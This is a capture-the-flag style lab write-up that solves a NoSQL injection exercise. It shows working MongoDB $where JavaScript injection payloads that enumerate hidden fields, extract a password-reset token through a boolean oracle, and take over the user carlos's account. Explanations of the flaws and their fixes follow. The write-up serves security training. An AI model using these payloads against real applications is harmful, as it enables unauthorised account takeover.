# Lab: Exploiting NoSQL operator injection to extract unknown fields

- **Lab Name:** Exploiting NoSQL operator injection to extract unknown fields
- **Vulnerability Type:** NoSQL injection — MongoDB operator injection + `$where` JavaScript injection, boolean-based field enumeration and token extraction
- **Difficulty:** Apprentice
- **Status:** SOLVED 28 Nov 2026 (banner verified)
- **Instance:** https://0a2400e903bb9334805f26da00180093.web-security-academy.net/
- **Endpoint:** `POST /login` (`Content-Type: application/json`), `GET /forgot-password?forgotPwd=...`

## Solution

1. The login is JSON (`POST /login`). As in Lab 2, operator injection
   works, and a `$where` JavaScript expression can be injected as the
   `password` value. The oracle is the login result:
   - `$where` true → **"Account locked"** (carlos's account locks after
     the failed attempts — the message itself is the true signal).
   - `$where` false → **"Invalid username or password"**.
   - Sanity: `$where: "1"` → locked (true); `$where: "0"` → invalid (false).
2. **First request a password reset for carlos.** The reset token field
   does not exist on the user document until then: before the reset
   request the document has exactly 4 keys (`_id, username, password,
   email`); after `POST /forgot-password` (username=carlos + csrf) it
   has a 5th key. (The first enumeration run missed this and stopped at
   key 4 — the official solution's step 4, requesting the reset, must
   come before the field enumeration.)
3. Enumerate the field names with the `$where` oracle:

   ```json
   {"username": "carlos", "password": {"$ne": "invalid"},
    "$where": "Object.keys(this)[i].match('^.{pos}c.*')"}
   ```

   - `keys[0]` = `_id`, `keys[1]` = `username`, `keys[2]` = `password`,
     `keys[3]` = `email`, `keys[4]` = `forgotPwd`, `keys[5]` = (none).
   - `forgotPwd` is the password-reset token field.
4. Verify the endpoint: `GET /forgot-password?forgotPwd=invalid`
   returns **"Invalid token"** (a wrong parameter name returns the
   normal page instead).
5. Extract the token value the same way:

   ```json
   {"username": "carlos", "password": {"$ne": "invalid"},
    "$where": "this.forgotPwd.match('^.{pos}c.*')"}
   ```

   - `typeof this.forgotPwd` is `string`, length 16, value
     `b1228b60512acf7c` (first char `b`).
6. Open the reset page `GET /forgot-password?forgotPwd=b1228b60512acf7c`
   — it renders the new-password form (csrf + hidden `forgotPwd` +
   `new-password-1` / `new-password-2`). Submit it with
   `username=carlos`, the token, the csrf, and a new password
   (`carlos1234`). Note: the POST also requires the `username` field —
   without it the endpoint answers HTTP 400 "Missing parameter
   'username'". The reset returns HTTP 200 (home page).
7. Log in as carlos with the new password (JSON login) → the home page
   shows "Congratulations, you solved the lab!" — banner verified.

## Practical Explanation

This lab chains three NoSQL weaknesses. First, the JSON login passes
client-supplied objects straight into a MongoDB query, so a `$where`
string becomes arbitrary JavaScript executed against the user document
— a boolean oracle (locked vs. invalid) that can test any expression.
Second, `Object.keys(this)` in that JavaScript exposes the document's
schema, so an attacker can discover fields the UI never shows — here
the `forgotPwd` reset-token field, which only materialises after a
reset is requested. Third, the reset endpoint trusts the token alone:
whoever knows the token can set the victim's password, no email access
needed. The fix, as in Lab 2, is strict type validation on every value
that reaches a query (never let an object become an operator), plus
never using `$where` with user input, plus a reset flow that verifies
the token through a channel the attacker cannot reach.

## Lessons Learned

- A boolean oracle (`Account locked` vs. `Invalid username or
  password`) is enough to enumerate an entire document: field names,
  then field values, one character at a time.
- State matters: the token field did not exist until a reset was
  requested — enumerate fields only after triggering the flow that
  creates them.
- When a form POST fails with "Missing parameter", read the endpoint's
  expectations: this reset needed `username` in the body even though
  the token was already in the URL.
- JSON vs. form login matters per lab: Lab 4's `/login` only accepts
  JSON (a form-encoded login returns 400), while Lab 3's only accepts
  form-encoded (a JSON login returns 400 "Missing parameter 'csrf'").
